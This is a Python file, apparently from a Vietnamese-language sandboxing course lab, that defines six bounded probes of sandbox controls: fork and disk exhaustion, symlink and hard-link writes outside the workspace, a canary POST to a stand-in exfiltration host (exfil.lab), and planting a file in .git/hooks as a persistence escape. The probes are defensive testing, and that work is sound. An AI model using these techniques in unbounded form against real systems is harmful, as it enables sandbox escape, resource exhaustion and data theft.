"""Sáu probe tấn công chính sandbox của bạn (phần 4 + assignment bài 3.2). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.

WHY ghi lại lý do thật của từng kết quả (errno, thông điệp, HTTP status) để kiểm định "blocked"
là chặn thật hay blocked giả (assignment bài 3.4). run_probes.py --why FILE ghi WHY ra file.
"""
import errno
import os
import subprocess
import urllib.error
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
# Repo git mà probe 6 thử cài hook. Mặc định: repo lab (thư mục chạy lệnh), nằm NGOÀI vùng ghi.
GIT_DIR = os.environ.get("D24_GIT_DIR", os.path.abspath(".git"))

WHY: dict[str, str] = {}


def _err(e: BaseException) -> str:
    code = getattr(e, "errno", None)
    name = errno.errorcode.get(code, "?") if isinstance(code, int) else "-"
    return f"{e.__class__.__name__} errno={code} ({name}): {e}"


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        WHY["fork_bomb"] = f"tạo đủ {n} process"
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError as e:                                 # EAGAIN: Resource temporarily unavailable
        WHY["fork_bomb"] = f"dừng ở process thứ {len(procs) + 1}: {_err(e)}"
        return "blocked"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        WHY["disk_fill"] = "không có chỗ nào ghi được"
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    written = 0
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
                written += 1
        WHY["disk_fill"] = f"ghi đủ {mb} MB vào {path}"
        return "LEAKED"
    except OSError as e:
        WHY["disk_fill"] = f"{path} sau {written} MB: {_err(e)}"
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str, name: str) -> str:
    step = "tạo link"
    try:
        make_link(OUTSIDE, link)
        step = "ghi xuyên link"
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        WHY[name] = f"ghi được {OUTSIDE} qua {link}"
        return "LEAKED"
    except OSError as e:
        WHY[name] = f"{step}: {_err(e)}"
        return "blocked"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"), "symlink_traversal")


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"), "hard_link")


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        WHY["exfiltration"] = f"POST {EXFIL_URL} thành công"
        return "LEAKED"
    except urllib.error.HTTPError as e:
        WHY["exfiltration"] = f"HTTP {e.code} {e.reason}; proxy={os.environ.get('HTTP_PROXY') or os.environ.get('http_proxy')}"
        return "blocked"
    except OSError as e:                                 # URLError bọc lỗi socket thật trong .reason
        reason = getattr(e, "reason", None)
        WHY["exfiltration"] = _err(reason) if isinstance(reason, BaseException) else _err(e)
        return "blocked"


def git_hook_probe() -> str:
    """Probe 6 · cài cắm tồn tại lâu dài qua .git/hooks.

    Kẻ tấn công trong sandbox ghi một hook vào repo; lần sau người dùng chạy git (NGOÀI sandbox),
    hook chạy với đủ quyền của họ — thoát sandbox mà không cần lỗ hổng nào.

    Có giới hạn, an toàn khi lỡ chạy ngoài sandbox:
      - chỉ tạo MỘT file nhỏ bằng O_CREAT|O_EXCL: không bao giờ ghi đè hook có sẵn;
      - quyền 0644 (không executable) và tên không phải hook git (`*.d24probe`): git không bao giờ chạy nó;
      - xóa ngay trong finally, chỉ xóa file do chính probe tạo ra.

    Chỉ tính "blocked" khi lỗi đúng loại mà lớp phòng thủ tạo ra:
      EROFS (bind read-only của bubblewrap / --read-only, ro mount), EACCES/EPERM (Seatbelt, quyền file).
    Thiếu thư mục hooks (ENOENT), file đã tồn tại (EEXIST)... KHÔNG phải sandbox chặn → trả "error: ...",
    asr.py tính là lọt, để không bao giờ báo blocked giả.
    """
    hooks = os.path.join(GIT_DIR, "hooks")
    target = os.path.join(hooks, "post-checkout.d24probe")
    if not os.path.isdir(hooks):
        WHY["git_hook_persistence"] = f"không có thư mục {hooks}"
        return f"error: không có {hooks} — không có gì để thử, không tính là blocked"
    created = False
    try:
        fd = os.open(target, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o644)
        created = True
        with os.fdopen(fd, "w") as f:
            f.write("#!/bin/sh\n# d24 probe 6: file vô hại, không executable, bị xóa ngay\n")
        WHY["git_hook_persistence"] = f"tạo được {target}"
        return "LEAKED"
    except OSError as e:
        WHY["git_hook_persistence"] = f"{target}: {_err(e)}"
        if e.errno in (errno.EROFS, errno.EACCES, errno.EPERM):
            return "blocked"
        return f"error: {e}"
    finally:
        if created and os.path.isfile(target):
            os.remove(target)
